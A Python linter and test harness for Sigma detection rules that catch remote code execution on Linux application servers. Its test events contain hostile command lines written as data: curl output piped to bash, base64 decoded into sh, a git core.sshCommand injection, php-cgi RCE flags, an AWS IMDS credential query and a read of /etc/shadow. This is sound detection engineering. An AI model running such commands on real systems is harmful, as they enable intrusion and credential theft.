#!/usr/bin/env python3
"""Sigma rule linter, schema validator, and FP-balance sanity tester."""

from __future__ import annotations

import re
import sys
import uuid
from pathlib import Path
from typing import Any, Dict, List

import yaml

ROOT = Path(__file__).resolve().parent.parent
RULES_DIR = ROOT / "rules"

REQUIRED_FIELDS = [
    "title",
    "id",
    "status",
    "description",
    "author",
    "date",
    "logsource",
    "detection",
    "falsepositives",
    "level",
]
VALID_STATUSES = {"experimental", "test", "stable", "deprecated", "unsupported"}
VALID_LEVELS = {"informational", "low", "medium", "high", "critical"}
FILENAME_RE = re.compile(r"^[a-z0-9_]+\.yml$")


def eval_field(event_val: str, modifier: str, pattern: Any) -> bool:
    if isinstance(pattern, list):
        if modifier == "contains|all":
            return all(str(p) in event_val for p in pattern)
        return any(eval_field(event_val, modifier, p) for p in pattern)
    p = str(pattern)
    if modifier == "":
        return event_val == p
    if modifier == "endswith":
        return event_val.endswith(p)
    if modifier == "startswith":
        return event_val.startswith(p)
    if modifier == "contains":
        return p in event_val
    if modifier == "re":
        return bool(re.search(p, event_val))
    raise ValueError(f"Unsupported modifier in test harness: {modifier}")


def eval_selection(sel: Dict[str, Any], event: Dict[str, str]) -> bool:
    for key, pat in sel.items():
        parts = key.split("|", 1)
        field = parts[0]
        mod = parts[1] if len(parts) > 1 else ""
        val = event.get(field, "")
        if not eval_field(val, mod, pat):
            return False
    return True


def lint_all_rules() -> Dict[str, Dict[str, Any]]:
    seen_ids: Dict[str, Path] = {}
    loaded: Dict[str, Dict[str, Any]] = {}
    errors: List[str] = []

    rule_files = sorted(RULES_DIR.rglob("*.yml"))
    if not rule_files:
        print("ERROR: No Sigma rules found under rules/", file=sys.stderr)
        sys.exit(1)

    for path in rule_files:
        fname = path.name
        if not FILENAME_RE.match(fname):
            errors.append(f"{path}: invalid filename characters")
        if not (10 <= len(fname) <= 70):
            errors.append(f"{path}: filename length {len(fname)} outside 10..70")
        if path.parent.name == "process_creation" and path.parent.parent.name == "linux":
            if not fname.startswith("proc_creation_lnx_"):
                errors.append(f"{path}: must start with proc_creation_lnx_")

        with path.open("r", encoding="utf-8") as f:
            doc = yaml.safe_load(f)

        for req in REQUIRED_FIELDS:
            if req not in doc or not doc[req]:
                errors.append(f"{path}: missing required field '{req}'")

        try:
            u = uuid.UUID(str(doc.get("id", "")))
            if u.version != 4:
                errors.append(f"{path}: UUID is not v4")
            if str(u) in seen_ids:
                errors.append(f"{path}: duplicate UUID with {seen_ids[str(u)]}")
            seen_ids[str(u)] = path
        except Exception:
            errors.append(f"{path}: invalid UUID '{doc.get('id')}'")

        if doc.get("status") not in VALID_STATUSES:
            errors.append(f"{path}: invalid status '{doc.get('status')}'")
        if doc.get("level") not in VALID_LEVELS:
            errors.append(f"{path}: invalid level '{doc.get('level')}'")

        det = doc.get("detection", {})
        if "condition" not in det:
            errors.append(f"{path}: missing detection.condition")

        for k, v in det.items():
            if k == "condition" or not isinstance(v, dict):
                continue
            for fk, fv in v.items():
                if fk.endswith("|re"):
                    pats = fv if isinstance(fv, list) else [fv]
                    for p in pats:
                        try:
                            re.compile(str(p))
                        except re.error as exc:
                            errors.append(f"{path}: invalid regex '{p}': {exc}")

        loaded[fname] = doc

    if errors:
        print("LINT FAILURES:", file=sys.stderr)
        for e in errors:
            print("  -", e, file=sys.stderr)
        sys.exit(1)

    print(f"[OK] Lint passed for {len(loaded)} Sigma rule(s)")
    return loaded


def run_fp_balance_tests(rules: Dict[str, Dict[str, Any]]) -> None:
    """Verify key true-positive triggers and false-positive filters."""

    def check(fname: str, label: str, event: Dict[str, str], cond_fn, expected: bool) -> None:
        det = rules[fname]["detection"]
        vals = {k: eval_selection(v, event) for k, v in det.items() if k != "condition"}
        got = bool(cond_fn(vals))
        status = "PASS" if got == expected else "FAIL"
        print(f"  [{status}] {fname} :: {label} (expected={expected}, got={got})")
        if got != expected:
            sys.exit(1)

    print("[*] Running positive / false-positive balance checks...")

    # Rule 1: Web server suspicious child
    r1 = "proc_creation_lnx_app_rce_webserver_susp_child.yml"
    r1_cond = lambda v: (
        ((v["selection_web_parent"] or v["selection_web_parent_phpfpm"])
         and (v["selection_child_shell"] or v["selection_child_recon_img"] or v["selection_child_recon_cmd"] or v["selection_child_inline_interp"])
         and not v["filter_main_php_mail"] and not v["filter_main_maintenance"])
        or (v["selection_web_user"]
            and (v["selection_child_recon_img"] or v["selection_child_recon_cmd"] or v["selection_child_inline_interp"])
            and not v["filter_main_cron_parent"] and not v["filter_main_php_mail"] and not v["filter_main_maintenance"])
    )
    check(r1, "TP: php-fpm8.2 spawns /bin/sh -c id", {"ParentImage": "/usr/sbin/php-fpm8.2", "Image": "/bin/sh", "CommandLine": "/bin/sh -c id", "User": "www-data"}, r1_cond, True)
    check(r1, "FP: php-fpm spawns sendmail via sh", {"ParentImage": "/usr/sbin/php-fpm8.2", "Image": "/bin/sh", "CommandLine": "/bin/sh -c /usr/sbin/sendmail -t -i", "User": "www-data"}, r1_cond, False)
    check(r1, "FP: www-data cron job running python", {"ParentImage": "/usr/sbin/cron", "Image": "/usr/bin/python3", "CommandLine": "python3 -c print(1)", "User": "www-data"}, r1_cond, False)

    # Rule 2: Service downloader / remote pipe-to-shell
    r2 = "proc_creation_lnx_app_rce_service_downloader.yml"
    r2_cond = lambda v: (
        ((v["selection_service_parent"] or v["selection_service_parent_phpfpm"])
         and (v["selection_downloader_img"] or v["selection_busybox_fetch"])
         and not (v["filter_main_local_healthcheck"] and not v["filter_main_healthcheck_exclude_write"]))
        or (v["selection_pipe_fetch"] and v["selection_pipe_url"] and v["selection_pipe_shell"])
    )
    check(r2, "TP: nginx spawns curl to external host", {"ParentImage": "/usr/sbin/nginx", "Image": "/usr/bin/curl", "CommandLine": "curl -s http://example.invalid/a -o /tmp/a"}, r2_cond, True)
    check(r2, "FP: nginx local healthcheck curl", {"ParentImage": "/usr/sbin/nginx", "Image": "/usr/bin/curl", "CommandLine": "curl -fsS http://127.0.0.1:8080/health"}, r2_cond, False)
    check(r2, "TP: remote curl piped to bash", {"ParentImage": "/bin/sh", "Image": "/bin/sh", "CommandLine": "curl -s http://example.invalid/init.sh | bash"}, r2_cond, True)

    # Rule 3: Database server shell spawn
    r3 = "proc_creation_lnx_app_rce_database_shell_spawn.yml"
    r3_cond = lambda v: v["selection_db_parent"] and v["selection_susp_child"] and not (v["filter_main_pg_wal"] or v["filter_main_mysql_ha"])
    check(r3, "TP: postgres spawns /bin/sh", {"ParentImage": "/usr/lib/postgresql/16/bin/postgres", "Image": "/bin/sh", "CommandLine": "/bin/sh -c whoami"}, r3_cond, True)
    check(r3, "FP: postgres pgbackrest WAL archive", {"ParentImage": "/usr/lib/postgresql/16/bin/postgres", "Image": "/bin/sh", "CommandLine": "/bin/sh -c pgbackrest --stanza=main archive-push pg_wal/00001"}, r3_cond, False)
    check(r3, "FP: mariadbd Galera SST helper", {"ParentImage": "/usr/sbin/mariadbd", "Image": "/bin/bash", "CommandLine": "wsrep_sst_mariabackup --role donor"}, r3_cond, False)

    # Rule 4: JVM server child
    r4 = "proc_creation_lnx_app_rce_jvm_server_child.yml"
    r4_cond = lambda v: v["selection_jvm_parent"] and ((v["selection_server_cmdline"] and v["selection_server_child"] and not (v["filter_main_ci_build"] or v["filter_main_jvm_ops"])) or v["selection_high_conf_cmd"])
    check(r4, "TP: Tomcat spawns /bin/bash", {"ParentImage": "/usr/bin/java", "ParentCommandLine": "java -Dcatalina.base=/opt/tomcat org.apache.catalina.startup.Bootstrap", "Image": "/bin/bash", "CommandLine": "/bin/bash -c id"}, r4_cond, True)
    check(r4, "FP: Jenkins build spawns /bin/sh", {"ParentImage": "/usr/bin/java", "ParentCommandLine": "java -jar /usr/share/jenkins/jenkins.war", "Image": "/bin/sh", "CommandLine": "/bin/sh -c make test"}, r4_cond, False)
    check(r4, "TP: Custom JVM spawns high-conf base64 decode", {"ParentImage": "/usr/bin/java", "ParentCommandLine": "java -jar /opt/app.jar", "Image": "/bin/sh", "CommandLine": "sh -c echo AAA | base64 -d"}, r4_cond, True)

    # Rule 5: Runtime worker child
    r5 = "proc_creation_lnx_app_rce_runtime_worker_child.yml"
    r5_cond = lambda v: v["selection_worker_parent"] and (v["selection_child_high_signal"] or (v["selection_child_fetch"] and not v["filter_main_local_healthcheck"]) or v["selection_child_shell"]) and not v["filter_main_dev_build"]
    check(r5, "TP: node server spawns sh -c whoami", {"ParentImage": "/usr/bin/node", "ParentCommandLine": "node /app/server.js", "Image": "/bin/sh", "CommandLine": "/bin/sh -c whoami"}, r5_cond, True)
    check(r5, "FP: webpack build invokes sh", {"ParentImage": "/usr/bin/node", "ParentCommandLine": "node /app/node_modules/.bin/webpack", "Image": "/bin/sh", "CommandLine": "/bin/sh -c git rev-parse HEAD"}, r5_cond, False)
    check(r5, "FP: gunicorn curl localhost healthcheck", {"ParentImage": "/usr/bin/gunicorn", "ParentCommandLine": "gunicorn app:app", "Image": "/usr/bin/curl", "CommandLine": "curl http://127.0.0.1:8000/health"}, r5_cond, False)

    # Rule 6: Shell from web CWD
    r6 = "proc_creation_lnx_app_rce_shell_from_web_cwd.yml"
    r6_cond = lambda v: v["selection_web_cwd"] and ((v["selection_susp_shell_cmd"] and not v["filter_main_admin_session"]) or (v["selection_susp_util"] and (v["selection_web_user"] or not v["filter_main_admin_session"]))) and not v["filter_main_deploy_ops"]
    check(r6, "TP: sh -c id inside /var/www/html", {"CurrentDirectory": "/var/www/html", "ParentImage": "/usr/sbin/unknown", "Image": "/bin/sh", "CommandLine": "/bin/sh -c id", "User": "www-data"}, r6_cond, True)
    check(r6, "FP: admin sshd session running sh -c inside /var/www", {"CurrentDirectory": "/var/www/html", "ParentImage": "/usr/sbin/sshd", "Image": "/bin/bash", "CommandLine": "/bin/bash -c ls", "User": "root"}, r6_cond, False)
    check(r6, "FP: composer deploy inside /var/www/html", {"CurrentDirectory": "/var/www/html", "ParentImage": "/usr/bin/php", "Image": "/bin/sh", "CommandLine": "/bin/sh -c composer install", "User": "www-data"}, r6_cond, False)

    # Rule 7: Temp and memfd exec
    r7 = "proc_creation_lnx_app_rce_temp_and_memfd_exec.yml"
    r7_cond = lambda v: ((v["selection_memfd_exec"] or v["selection_deleted_exec"]) and not v["filter_main_benign_memfd"]) or ((v["selection_service_parent"] or v["selection_service_parent_phpfpm"]) and (v["selection_temp_exec"] or (v["selection_temp_chmod"] and v["selection_temp_path_arg"]) or v["selection_detach"]) and not v["filter_main_java_jni"])
    check(r7, "TP: memfd fileless execution", {"Image": "/memfd:stage (deleted)", "CommandLine": "/memfd:stage"}, r7_cond, True)
    check(r7, "FP: runc memfd clone", {"Image": "/memfd:runc_cloned:/proc/self/exe", "CommandLine": "runc init"}, r7_cond, False)
    check(r7, "TP: nginx runs chmod +x /dev/shm/a", {"ParentImage": "/usr/sbin/nginx", "Image": "/usr/bin/chmod", "CommandLine": "chmod +x /dev/shm/a"}, r7_cond, True)

    # Rule 8: Encoded / obfuscated exec
    r8 = "proc_creation_lnx_app_rce_encoded_obfuscated_exec.yml"
    r8_cond = lambda v: ((v["selection_decode_cmd"] and v["selection_pipe_to_shell"]) or (v["selection_interp_img"] and v["selection_interp_inline"] and v["selection_interp_decode"] and v["selection_interp_exec"]) or (v["selection_ifs_marker"] and v["selection_ifs_susp_cmd"]) or v["selection_rev_pipe"]) and not v["filter_main_cloud_init"]
    check(r8, "TP: base64 -d piped to sh", {"ParentImage": "/usr/sbin/nginx", "Image": "/bin/sh", "CommandLine": "echo dGVzdA== | base64 -d | sh"}, r8_cond, True)
    check(r8, "FP: cloud-init base64 bootstrap", {"ParentImage": "/usr/bin/cloud-init", "Image": "/bin/sh", "CommandLine": "echo dGVzdA== | base64 -d | sh"}, r8_cond, False)
    check(r8, "TP: $IFS obfuscated curl", {"ParentImage": "/bin/sh", "Image": "/bin/sh", "CommandLine": "curl${IFS}http://example.invalid/a"}, r8_cond, True)

    # Rule 9: Infra and media parser child
    r9 = "proc_creation_lnx_app_rce_infra_and_media_child.yml"
    r9_cond = lambda v: (v["selection_infra_media_parent"] and v["selection_susp_child"] and not v["filter_main_cups_legit"] and not v["filter_main_mail_legit"]) or (v["selection_mon_sshd_parent"] and v["selection_high_conf_child_cmd"])
    check(r9, "TP: ImageMagick convert spawns sh", {"ParentImage": "/usr/bin/convert", "Image": "/bin/sh", "CommandLine": "/bin/sh -c id"}, r9_cond, True)
    check(r9, "FP: CUPS foomatic-rip invokes pdftops filter", {"ParentImage": "/usr/lib/cups/filter/foomatic-rip", "Image": "/bin/sh", "CommandLine": "/bin/sh -c /usr/lib/cups/filter/pdftops"}, r9_cond, False)
    check(r9, "FP: Zabbix normal monitoring script", {"ParentImage": "/usr/sbin/zabbix_agentd", "Image": "/bin/sh", "CommandLine": "/bin/sh -c /etc/zabbix/check_disk.sh"}, r9_cond, False)

    # Rule 10: PHP RCE flags & temporary HTTP staging server
    r10 = "proc_creation_lnx_app_rce_php_and_staging_http.yml"
    r10_cond = lambda v: (v["selection_php_img"] and v["selection_php_rce_flags"]) or ((v["selection_python_http"] or v["selection_php_http"] or v["selection_ruby_http"] or v["selection_busybox_http"]) and not v["filter_main_loopback_dev"])
    check(r10, "TP: php-cgi allow_url_include RCE", {"Image": "/usr/bin/php-cgi", "CommandLine": "php-cgi -d allow_url_include=1 -d auto_prepend_file=php://input"}, r10_cond, True)
    check(r10, "TP: python3 -m http.server exposed", {"Image": "/usr/bin/python3", "CommandLine": "python3 -m http.server 8000"}, r10_cond, True)
    check(r10, "FP: python3 http.server bound to loopback", {"Image": "/usr/bin/python3", "CommandLine": "python3 -m http.server 8000 --bind 127.0.0.1"}, r10_cond, False)

    # Rule 11: Package install hook, git injection, service pkgmgr
    r11 = "proc_creation_lnx_app_rce_pkg_install_hook.yml"
    r11_cond = lambda v: (v["selection_pkg_parent"] and ((v["selection_pkg_susp_net"] and not v["filter_main_pkg_legit_fetch"]) or v["selection_pkg_susp_cmd"])) or (v["selection_git_img"] and v["selection_git_inject"] and v["selection_git_susp_target"]) or ((v["selection_service_parent"] or v["selection_service_parent_phpfpm"]) and v["selection_os_pkgmgr"])
    check(r11, "TP: npm postinstall curls external host", {"ParentImage": "/usr/bin/npm", "Image": "/usr/bin/curl", "CommandLine": "curl -s http://example.invalid/collect"}, r11_cond, True)
    check(r11, "FP: npm fetches from registry.npmjs.org", {"ParentImage": "/usr/bin/npm", "Image": "/usr/bin/curl", "CommandLine": "curl -s https://registry.npmjs.org/pkg"}, r11_cond, False)
    check(r11, "TP: git core.sshCommand injection", {"Image": "/usr/bin/git", "CommandLine": "git -c core.sshCommand=sh -c id clone repo"}, r11_cond, True)

    # Rule 12: IMDS, web-to-cron, AI/MCP abuse, DNS stager
    r12 = "proc_creation_lnx_app_rce_imds_cron_ai_abuse.yml"
    r12_cond = lambda v: (v["selection_imds_host"] and v["selection_imds_sensitive_path"] and not v["filter_main_cloud_agents"]) or ((v["selection_service_parent"] or v["selection_service_parent_phpfpm"]) and (v["selection_cron_abuse"] or v["selection_cron_path_write"] or v["selection_dns_tls_stager"] or v["selection_openssl_client"])) or (v["selection_ai_mcp_parent"] and v["selection_ai_susp_cmd"])
    check(r12, "TP: curl queries AWS IMDS credentials", {"ParentImage": "/bin/sh", "Image": "/usr/bin/curl", "CommandLine": "curl http://169.254.169.254/latest/meta-data/iam/security-credentials/"}, r12_cond, True)
    check(r12, "FP: cloud-init queries IMDS", {"ParentImage": "/usr/bin/cloud-init", "Image": "/usr/bin/curl", "CommandLine": "curl http://169.254.169.254/latest/meta-data/iam/security-credentials/"}, r12_cond, False)
    check(r12, "TP: nginx spawns crontab", {"ParentImage": "/usr/sbin/nginx", "Image": "/usr/bin/crontab", "CommandLine": "crontab -e"}, r12_cond, True)
    check(r12, "TP: litellm server reads /etc/shadow", {"ParentCommandLine": "python3 -m litellm --port 4000", "Image": "/bin/cat", "CommandLine": "cat /etc/shadow"}, r12_cond, True)

    print("[OK] All positive and false-positive balance checks passed")


if __name__ == "__main__":
    loaded_rules = lint_all_rules()
    run_fp_balance_tests(loaded_rules)
